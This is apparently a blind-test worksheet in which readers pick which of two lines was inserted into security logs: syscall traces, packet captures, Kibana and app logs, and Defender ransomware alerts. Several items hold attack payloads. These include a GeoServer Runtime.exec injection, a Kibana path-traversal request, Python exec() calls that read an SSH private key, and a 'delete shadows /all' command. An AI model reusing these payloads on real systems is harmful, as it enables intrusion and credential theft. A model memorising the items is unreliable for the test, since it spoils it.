# Blind test: which line was inserted?

For each question, one of A and B was inserted by a researcher. Write A or B. Don't open the key file until you're done. About 20 minutes.

## Question 1

Context lines (original):

    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584208934", "evt.num": 2851562, "evt.time": "18:13:10.584208934", "evt.type": "access", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584083422", "evt.num": 2851550, "evt.time": "18:13:10.584083422", "evt.type": "fstat", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584192510", "evt.num": 2851560, "evt.time": "18:13:10.584192510", "evt.type": "close", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584160624", "evt.num": 2851558, "evt.time": "18:13:10.584160624", "evt.type": "fstat", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.583836040", "evt.num": 2851544, "evt.time": "18:13:10.583836040", "evt.type": "execve", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584223736", "evt.num": 2851564, "evt.time": "18:13:10.584223736", "evt.type": "openat", "fd.name": "/quicklog/tls/haswell/avx512_1/x86_64/libc.so.6", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}

**A:** `{"proc.name": "jspawnhelper", "proc.cmdline": "jspawnhelper", "evt.type": "stat", "evt.time": "18:13:10.584233144", "evt.num": 2851566, "evt.datetime": "12/01/2025 6:13 PM", "container.id": "96bff001cb67"}`

**B:** `{"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584129863", "evt.num": 2851552, "evt.time": "18:13:10.584129863", "evt.type": "close", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}`

Inserted: ____

## Question 2

Context lines (original):

    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584083422", "evt.num": 2851550, "evt.time": "18:13:10.584083422", "evt.type": "fstat", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584160624", "evt.num": 2851558, "evt.time": "18:13:10.584160624", "evt.type": "fstat", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584223736", "evt.num": 2851564, "evt.time": "18:13:10.584223736", "evt.type": "openat", "fd.name": "/quicklog/tls/haswell/avx512_1/x86_64/libc.so.6", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584208934", "evt.num": 2851562, "evt.time": "18:13:10.584208934", "evt.type": "access", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.583836040", "evt.num": 2851544, "evt.time": "18:13:10.583836040", "evt.type": "execve", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584150304", "evt.num": 2851554, "evt.time": "18:13:10.584150304", "evt.type": "openat", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}

**A:** `{"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584129863", "evt.num": 2851552, "evt.time": "18:13:10.584129863", "evt.type": "close", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}`

**B:** `{"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.565603336", "evt.num": 2851058, "evt.time": "18:13:10.565603336", "evt.type": "stat", "proc.cmdline": "qtp1233327519-2 -agentlib:jdwp=transport=dt_socket,server=y,suspend=n,address=*:5005 -Xbootclasspath/a:/mnt/geoserver/webapps/geoserver/WEB-INF/lib/marlin-0.9.3.jar -Dsun.java2d.renderer=org.marlin.pisces.MarlinRenderingEngine -Djetty.base=/mnt/geoserver -DGEOSERVER_DATA_DIR=/mnt/geoserver/data_dir -Djava.awt.headless=true -DSTOP.PORT=8079 -DSTOP.KEY=geoserver -jar /mnt/geoserver/start.jar", "proc.name": "qtp1233327519-2"}`

Inserted: ____

## Question 3

Context lines (original):

    2025-05-31 00:16:32,081 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;global a;a=os.path.abspath(os.curdir)")
    2025-05-31 00:16:40,113 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;os.chdir('..');os.chdir('/');os.chdir('app');global a;a=os.listdir('.')")

**A:** `2025-05-31 00:16:41,120 - /app/app.py[line:134] - INFO: admin admin solve exec("global a;a=sorted([3,1,2])")`

**B:** `2025-05-31 00:16:44,137 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;os.chdir('..');os.chdir('data');global a;a=os.listdir('.')")`

Inserted: ____

## Question 4

Context lines (original):


**A:** `{"frame.number": "6123", "frame.time_epoch": "1736705625.820382000", "http.host": "192.168.123.3:8080", "http.request.method": "GET", "http.request.uri": "/geoserver/web/org.geoserver.web.demo.MapPreviewPage?410-1.ILinkListener-table-navigatorBottom-navigator-last&amp;filter=false", "ip.dst": "192.168.123.3", "ip.src": "192.168.123.2"}`

**B:** `{"frame.number": "5790", "frame.time_epoch": "1736705590.295472000", "http.host": "192.168.123.3:8080", "http.request.method": "GET", "http.request.uri": "/geoserver/wfs?service=WFS&version=2.0.0&request=GetPropertyValue&typeNames=sf:archsites&valueReference=exec(java.lang.Runtime.getRuntime(),'touch%20/tmp/success1')", "ip.dst": "192.168.123.3", "ip.src": "192.168.123.2"}`

Inserted: ____

## Question 5

Context lines (original):

    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584129863", "evt.num": 2851552, "evt.time": "18:13:10.584129863", "evt.type": "close", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584192510", "evt.num": 2851560, "evt.time": "18:13:10.584192510", "evt.type": "close", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584066603", "evt.num": 2851546, "evt.time": "18:13:10.584066603", "evt.type": "openat", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584208934", "evt.num": 2851562, "evt.time": "18:13:10.584208934", "evt.type": "access", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584083422", "evt.num": 2851550, "evt.time": "18:13:10.584083422", "evt.type": "fstat", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}
    {"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584150304", "evt.num": 2851554, "evt.time": "18:13:10.584150304", "evt.type": "openat", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}

**A:** `{"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584156069", "evt.num": 2851556, "evt.time": "18:13:10.584156069", "evt.type": "read", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}`

**B:** `{"container.id": "96bff001cb67", "evt.datetime": "2025-01-12 18:13:10.584223736", "evt.num": 2851564, "evt.time": "18:13:10.584223736", "evt.type": "openat", "fd.name": "/quicklog/tls/haswell/avx512_1/x86_64/libc.so.6", "proc.cmdline": "jspawnhelper", "proc.name": "jspawnhelper"}`

Inserted: ____

## Question 6

Context lines (original):

    {"ClosedTime": "2024-06-20 09:49:35.325755+00:00", "CreatedTime": "2024-06-20 09:12:08.140000+00:00", "FirstActivityTime": "2024-06-20 09:12:08.140000+00:00", "IncidentNumber": "24", "LastActivityTime": "2024-06-20 09:12:08.140000+00:00", "Owner": "{}", "ProviderIncidentId": "323", "ProviderName": "Microsoft XDR", "Severity": "Low", "Status": "Closed", "TimeGenerated": "2024-06-20 09:49:35.326206+00:00", "Title": "Multiple threat families detected on multiple endpoints", "incident": "incident_5", "table": "SecurityIncident"}
    {"CreatedTime": "2024-06-20 08:53:45.523333+00:00", "FirstActivityTime": "2024-06-20 08:51:07.052079+00:00", "IncidentNumber": "20", "LastActivityTime": "2024-06-20 09:09:26.713364+00:00", "Owner": "{}", "ProviderIncidentId": "321", "ProviderName": "Microsoft XDR", "Severity": "High", "Status": "New", "TimeGenerated": "2024-06-20 09:54:39.995696+00:00", "Title": "Multi-stage incident involving Defense evasion & Lateral movement on multiple endpoints reported by multiple sources", "incident": "incident_5", "table": "SecurityIncident"}
    {"CreatedTime": "2024-06-20 09:12:08.223333+00:00", "FirstActivityTime": "2024-06-20 09:10:47.939539+00:00", "IncidentNumber": "21", "LastActivityTime": "2024-06-20 09:11:02.633880+00:00", "Owner": "{}", "ProviderIncidentId": "324", "ProviderName": "Microsoft XDR", "Severity": "High", "Status": "New", "TimeGenerated": "2024-06-20 09:15:11.943333+00:00", "Title": "Multi-stage incident involving Execution & Lateral movement including Ransomware on multiple endpoints", "incident": "incident_5", "table": "SecurityIncident"}
    {"CreatedTime": "2024-06-20 09:13:31.053333+00:00", "FirstActivityTime": "2024-06-20 09:09:26.712590+00:00", "IncidentNumber": "23", "LastActivityTime": "2024-06-20 09:09:26.713364+00:00", "Owner": "{}", "ProviderIncidentId": "327", "ProviderName": "Microsoft XDR", "Severity": "Medium", "Status": "New", "TimeGenerated": "2024-06-20 09:13:31.153333+00:00", "Title": "Network mapping reconnaissance (DNS) on one endpoint", "incident": "incident_5", "table": "SecurityIncident"}
    {"CreatedTime": "2024-06-17 05:59:10.946666+00:00", "FirstActivityTime": "2024-06-20 09:10:44.182747+00:00", "IncidentNumber": "5", "LastActivityTime": "2024-06-20 09:38:04.116591+00:00", "Owner": "{\"assignedTo\": \"Defender Experts\"}", "ProviderIncidentId": "107", "ProviderName": "Microsoft XDR", "Severity": "High", "Status": "Active", "TimeGenerated": "2024-06-20 09:54:40.664015+00:00", "Title": "Human-operated ransomware attack was launched from a compromised asset (attack disruption)", "incident": "incident_5", "table": "SecurityIncident"}
    {"CreatedTime": "2024-06-20 08:53:45.523333+00:00", "FirstActivityTime": "2024-06-20 08:51:07.052079+00:00", "IncidentNumber": "20", "LastActivityTime": "2024-06-20 09:09:26.713364+00:00", "Owner": "{}", "ProviderIncidentId": "321", "ProviderName": "Microsoft XDR", "Severity": "High", "Status": "New", "TimeGenerated": "2024-06-20 09:54:39.878845+00:00", "Title": "Multi-stage incident involving Defense evasion & Lateral movement on multiple endpoints reported by multiple sources", "incident": "incident_5", "table": "SecurityIncident"}

**A:** `{"CreatedTime": "2024-06-20 08:53:45.523333+00:00", "FirstActivityTime": "2024-06-20 08:51:07.052079+00:00", "IncidentNumber": "20", "LastActivityTime": "2024-06-20 09:07:44.781808+00:00", "Owner": "{}", "ProviderIncidentId": "321", "ProviderName": "Microsoft XDR", "Severity": "High", "Status": "New", "TimeGenerated": "2024-06-20 09:19:59.385276+00:00", "Title": "Multi-stage incident involving Defense evasion & Lateral movement on one endpoint", "incident": "incident_5", "table": "SecurityIncident"}`

**B:** `{"CreatedTime": "2024-06-20 09:12:08.140000+00:00", "FirstActivityTime": "2024-06-20 09:10:59.789757+00:00", "IncidentNumber": "24", "LastActivityTime": "2024-06-20 09:11:02.633880+00:00", "Owner": "{}", "ProviderIncidentId": "323", "ProviderName": "Microsoft XDR", "Severity": "Low", "Status": "New", "TimeGenerated": "2024-06-20 09:12:57.623333+00:00", "Title": "Command and Control behavior was blocked on multiple endpoints", "incident": "incident_5", "table": "SecurityIncident"}`

Inserted: ____

## Question 7

Context lines (original):

    {"type":"response","@timestamp":"2025-01-19T15:16:32Z","tags":[],"pid":7,"method":"get","statusCode":200,"req":{"url":"/api/console/api_server?sense_version=%40%40SENSE_VERSION&apis=..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Ftmp%2Fvulhub.js","method":"get","headers":{"host":"192.168.123.3:5601","user-agent":"User-Agent: Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Win64; x64; Trident/5.0)","accept-encoding":"gzip, deflate","accept":"*/*","connection":"keep-alive"},"remoteAddress":"192.168.123.2","userAgent":"192.168.123.2"},"res":{"statusCode":200,"responseTime":137,"contentLength":9},"message":"GET /api/console/api_server?sense_version=%40%40SENSE_VERSION&apis=..%2F..%2F..

**A:** `[Response] Path: /app/kibana, Status: 200`

**B:** `{"type":"error","@timestamp":"2025-01-19T15:16:29Z","tags":[],"pid":7,"level":"error","error":{"message":"Uncaught error: /etc/passwd: Unexpected token, expected ; (1:8)","name":"SyntaxError","stack":"SyntaxError: /etc/passwd: Unexpected token, expected ; (1:8)\n> 1 | root:x:0:0:root:/root:/bin/bash\n | ^\n 2 | daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n 3 | bin:x:2:2:bin:/bin:/usr/sbin/nologin\n 4 | sys:x:3:3:sys:/dev:/usr/sbin/nologin\n at Parser.pp$5.raise (/usr/share/kibana/node_modules/babylon/lib/index.js:4454:13)\n at Parser.pp.unexpected (/usr/share/kibana/node_modules/babylon/lib/index.js:1761:8)\n at Parser.pp.semicolon (/usr/share/kibana/node_modules/b`

Inserted: ____

## Question 8

Context lines (original):


**A:** `{"frame.number": "12694", "frame.time_epoch": "1737299792.082224000", "http.host": "192.168.123.3:5601", "http.request.method": "GET", "http.request.uri": "/api/console/api_server?sense_version=%40%40SENSE_VERSION&apis=../../../../../../../../../../../tmp/vulhub.js", "ip.dst": "192.168.123.3", "ip.src": "192.168.123.2"}`

**B:** `{"frame.number": "12619", "frame.time_epoch": "1737299790.943947000", "http.host": "192.168.123.3:5601", "http.request.method": "GET", "http.request.uri": "/api/console/api_server?sense_version=%40%40SENSE_VERSION&apis=es_2_0", "ip.dst": "192.168.123.3", "ip.src": "192.168.123.2"}`

Inserted: ____

## Question 9

Context lines (original):

    2025-05-31 00:16:40,113 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;os.chdir('..');os.chdir('/');os.chdir('app');global a;a=os.listdir('.')")
    2025-05-31 00:16:41,121 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;global a;a=os.listdir('.ssh')")

**A:** `2025-05-31 00:16:32,080 - /app/app.py[line:134] - INFO: admin admin solve exec("global a;a=sorted([3,1,2])")`

**B:** `2025-05-31 00:16:44,137 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;os.chdir('..');os.chdir('data');global a;a=os.listdir('.')")`

Inserted: ____

## Question 10

Context lines (original):

    {"type":"response","@timestamp":"2025-01-19T15:16:32Z","tags":[],"pid":7,"method":"get","statusCode":200,"req":{"url":"/api/console/api_server?sense_version=%40%40SENSE_VERSION&apis=..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Ftmp%2Fvulhub.js","method":"get","headers":{"host":"192.168.123.3:5601","user-agent":"User-Agent: Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Win64; x64; Trident/5.0)","accept-encoding":"gzip, deflate","accept":"*/*","connection":"keep-alive"},"remoteAddress":"192.168.123.2","userAgent":"192.168.123.2"},"res":{"statusCode":200,"responseTime":137,"contentLength":9},"message":"GET /api/console/api_server?sense_version=%40%40SENSE_VERSION&apis=..%2F..%2F..

**A:** `{"type":"error","@timestamp":"2025-01-19T15:16:29Z","tags":[],"pid":7,"level":"error","error":{"message":"Uncaught error: /etc/passwd: Unexpected token, expected ; (1:8)","name":"SyntaxError","stack":"SyntaxError: /etc/passwd: Unexpected token, expected ; (1:8)\n> 1 | root:x:0:0:root:/root:/bin/bash\n | ^\n 2 | daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n 3 | bin:x:2:2:bin:/bin:/usr/sbin/nologin\n 4 | sys:x:3:3:sys:/dev:/usr/sbin/nologin\n at Parser.pp$5.raise (/usr/share/kibana/node_modules/babylon/lib/index.js:4454:13)\n at Parser.pp.unexpected (/usr/share/kibana/node_modules/babylon/lib/index.js:1761:8)\n at Parser.pp.semicolon (/usr/share/kibana/node_modules/b`

**B:** `{"type":"response","@timestamp":"2025-01-19T15:20:49Z","tags":[],"pid":7,"method":"get","statusCode":200,"req":{"headers":{"accept":"*/*","accept-encoding":"gzip, deflate","connection":"keep-alive","host":"192.168.123.3:5601","user-agent":"python-requests/2.32.3"},"method":"get","remoteAddress":"192.168.123.2","url":"/app/kibana","userAgent":"192.168.123.2"},"res":{"contentLength":9,"responseTime":25,"statusCode":200},"message":"GET /app/kibana 200 25ms - 9.0B"}`

Inserted: ____

## Question 11

Context lines (original):

    2025-05-30 17:03:27,490 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;os.chdir('.ssh');global a;f=open('id_ed25519','r');a=f.read();f.close()")
    2025-05-30 17:03:19,447 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;global a;a=os.path.abspath(os.curdir)")
    2025-05-30 17:03:20,453 - /app/app.py[line:123] - INFO: admin admin login
    2025-05-30 17:03:20,455 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;import subprocess;os.chdir('..');os.chdir('..');os.chdir('..');os.chdir('tmp');subprocess.run(['touch', 'flag'])")
    2025-05-30 17:03:21,463 - /app/app.py[line:123] - INFO: admin admin login
    2025-05-30 17:03:29,509 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;global a;f=open('important_data.txt','r');a=f.read();f.close()")

**A:** `2025-05-30 17:03:53,951 - /app/app.py[line:134] - INFO: admin admin solve 32 + 70`

**B:** `2025-05-30 17:03:28,498 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;os.chdir('..');os.chdir('data');global a;a=os.listdir('.')")`

Inserted: ____

## Question 12

Context lines (original):

    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166146157", "evt.num": 1242543, "evt.time": "15:16:32.166146157", "evt.type": "read", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166059687", "evt.num": 1242521, "evt.time": "15:16:32.166059687", "evt.type": "open", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166191001", "evt.num": 1242553, "evt.time": "15:16:32.166191001", "evt.type": "access", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166123122", "evt.num": 1242537, "evt.time": "15:16:32.166123122", "evt.type": "close", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166180149", "evt.num": 1242551, "evt.time": "15:16:32.166180149", "evt.type": "close", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166067896", "evt.num": 1242526, "evt.time": "15:16:32.166067896", "evt.type": "read", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}

**A:** `{"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166213553", "evt.num": 1242555, "evt.time": "15:16:32.166213553", "evt.type": "open", "fd.name": "/etc/ld.so.cache", "proc.cmdline": "sh -c id", "proc.name": "sh"}`

**B:** `{"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166141420", "evt.num": 1242541, "evt.time": "15:16:32.166141420", "evt.type": "open", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}`

Inserted: ____

## Question 13

Context lines (original):

    {"alert_name": "Ransomware behavior detected in the file system", "alert_node_id": "160", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11u.vnevado.alpineskihouse.co", "description": "Suspicious file system changes might indicate ransomware activity. This potential ransomware activity might be indicative of mass encryption of files by ransomware. For more information, read the Ransomware: A pervasive and ongoing threat Threat Analytics report: https://security.microsoft.com/threatanalytics3/05658b6c-dc62-496d-ad3c-c6a795a33c27/analystreport Also read the Activity Profile: Iranian MOIS operators opportunistically deploy limited-impact wiper in response to Israel-Hamas war Threat Analytics report: https://security.microsoft.com/threatanalytics3/c6674205-df28-453a-9e42-0010b7979bdd/overview?tid4b2462a4-bbee-495 ...[truncated]", "display_name": "Ransomware behavior detected in the file system", "entities": "{\"host\": [\"vnevado-win11u\", \"bc00e484-d0e5-4da4-9472-95568cccc07e\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:32:20.289101+00:00", ...[truncated]
    {"alert_name": "System recovery setting tampering", "alert_node_id": "96", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win10s.vnevado.alpineskihouse.co", "description": "System recovery setting tampering has been observed on this device. Adversaries might be attempting to delete or remove built-in operating system data and turn off recovery services to prevent recovering a corrupted system. This may deny access to available backups and recovery options. Operating systems may contain features that can help fix corrupted systems, such as a backup catalog, volume shadow copies, and automatic repair features. Adversaries may stop or delete system recovery features to augment the effects of Data Destruction and Data Encrypted for Impact. Many native Windows utilities have been used by adversaries to ...[truncated]", "display_name": "System recovery setting tampering", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win10s\", \"f5b847aa-8712-4bf6-b4f7-ed6cd89e1505\"], \"process\": [\"5512__2024-06-20t09:10:50.2899021z__vssblatemp.exe delete shado ...[truncated]
    {"alert_name": "Possible lateral movement", "alert_node_id": "101", "alert_type": "MTP", "compromised_entity": "vnevado-win11u.vnevado.alpineskihouse.co", "description": "Lateral movement on another device was observed in close time proximity to a suspicious network event on this device. This could mean that an attacker is attempting to move laterally across devices to gather data or elevate privileges. This alert was triggered based on a Microsoft Defender for Endpoint alert.", "display_name": "Possible lateral movement", "entities": "{\"host\": [\"vnevado-win11u\", \"bc00e484-d0e5-4da4-9472-95568cccc07e\"], \"ip\": [\"38.142.109.10\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "Medium", "status": "Resolved", "time": "2024-06-20 09:24:31.988116+00:00", "vendor": "Microsoft"}
    {"alert_name": "Command and Control behavior was blocked", "alert_node_id": "73", "alert_type": "WindowsDefenderAv", "compromised_entity": "vnevado-win11u.vnevado.alpineskihouse.co", "description": "Malware and unwanted software are undesirable applications that perform annoying, disruptive, or harmful actions on affected machines. Some of these undesirable applications can replicate and spread from one machine to another. Others are able to receive commands from remote attackers and perform activities associated with cyber attacks. A malware is considered active if it is found running on the machine or it already has persistence mechanisms in place. Active malware detections are assigned higher severity ratings. Because this malware was active, take precautionary measures and check for residual signs of infection.", "display_name": "Command and Control behavior was blocked", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win11u\", \"bc00e484-d0e5-4da4-9472-95568cccc07e\"], \"process\": [\"5572__2024-06-20t09:32:04.8002759z__curl http://vectorsandarrows.com\"], ...[truncated]
    {"alert_name": "File backups were deleted", "alert_node_id": "121", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11u.vnevado.alpineskihouse.co", "description": "All file snapshots and shadow copies have been deleted via WMI or VSSAdmin which is common during Ransomware infection. For more information, read the Activity Profile: Iranian MOIS operators opportunistically deploy limited-impact wiper in response to Israel-Hamas war Threat Analytics report: https://security.microsoft.com/threatanalytics3/c6674205-df28-453a-9e42-0010b7979bdd/overview?tid4b2462a4-bbee-495a-a0e1-f23ae524cc9c", "display_name": "File backups were deleted", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win11u\", \"bc00e484-d0e5-4da4-9472-95568cccc07e\"], \"process\": [\"vssblatemp.exe\", \"1900__2024-06-20t09:32:02.4640548z__vssblatemp.exe delete shadows /all\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:32:04.988651+00:00", "vendor": "Microsoft"}
    {"alert_name": "Suspicious hands on keyboard user behavior", "alert_node_id": "66", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11t.vnevado.alpineskihouse.co", "description": "A change in typical user behavior has been observed on this device. Suspicious and anomalous user behavior might indicate that a user has been compromised. There have been several alerts associated with the user. Changes to frequency and usage pattern of tools or applications, or the user performing a series of unusual activities might indicate that this device is involved in a possible human-operated attack.", "display_name": "Suspicious hands on keyboard user behavior", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win11t\", \"e5799261-6720-4297-961e-bd9ca4275033\"], \"process\": [\"88__2024-06-20t09:29:42.3927529z__curl http://vectorsandarrows.com\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "Medium", "status": "Resolved", "time": "2024-06-20 09:29:51.087793+00:00", "vendor": "Microsoft"}

**A:** `{"alert_name": "Manatee Tempest activity group", "alert_node_id": "75", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11t.vnevado.alpineskihouse.co", "description": "The actor that Microsoft tracks as Manatee Tempest is a Russia-based cybercriminal group that has been active since June 2014. It was notorious for one of its earliest malware lexpaigns – the Dridex banking trojan. Manatee Tempest is also one of the first groups to be sanctioned by the Office of Foreign Assets Control (OFAC) in 2019. Manatee Tempest’s tactics rely on a partnership with Mustard Tempest, an access broker that facilitates access to target networks. Manatee Tempest has been observed targeting organizations across a diverse array of industries with methods such as drive-by download, including malvertising and FakeUp ...[truncated]", "display_name": "Manatee Tempest activity group", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win11t\", \"e5799261-6720-4297-961e-bd9ca4275033\"], \"ip\": [\"198.43.121.209\"], \"process\": [\"88__2024-06-20t09:29:42.3927529z__curl ...[truncated]`

**B:** `{"alert_name": "Command and Control behavior was blocked", "alert_node_id": "149", "alert_type": "WindowsDefenderAv", "compromised_entity": "vnevado-win11t.vnevado.alpineskihouse.co", "description": "Malware and unwanted software are undesirable applications that perform annoying, disruptive, or harmful actions on affected machines. Some of these undesirable applications can replicate and spread from one machine to another. Others are able to receive commands from remote attackers and perform activities associated with cyber attacks. A malware is considered active if it is found running on the machine or it already has persistence mechanisms in place. Active malware detections are assigned higher severity ratings. Because this malware was active, take precautionary measures and check for residual signs of infection.", "display_name": "Command and Control behavior was blocked", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win11t\", \"e5799261-6720-4297-961e-bd9ca4275033\"], \"process\": [\"88__2024-06-20t09:29:42.3927529z__curl http://vectorsandarrows.com\"], \ ...[truncated]`

Inserted: ____

## Question 14

Context lines (original):

    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166067896", "evt.num": 1242526, "evt.time": "15:16:32.166067896", "evt.type": "read", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166003992", "evt.num": 1242517, "evt.time": "15:16:32.166003992", "evt.type": "access", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166213553", "evt.num": 1242555, "evt.time": "15:16:32.166213553", "evt.type": "open", "fd.name": "/etc/ld.so.cache", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166059687", "evt.num": 1242521, "evt.time": "15:16:32.166059687", "evt.type": "open", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166075999", "evt.num": 1242532, "evt.time": "15:16:32.166075999", "evt.type": "fstat", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166180149", "evt.num": 1242551, "evt.time": "15:16:32.166180149", "evt.type": "close", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}

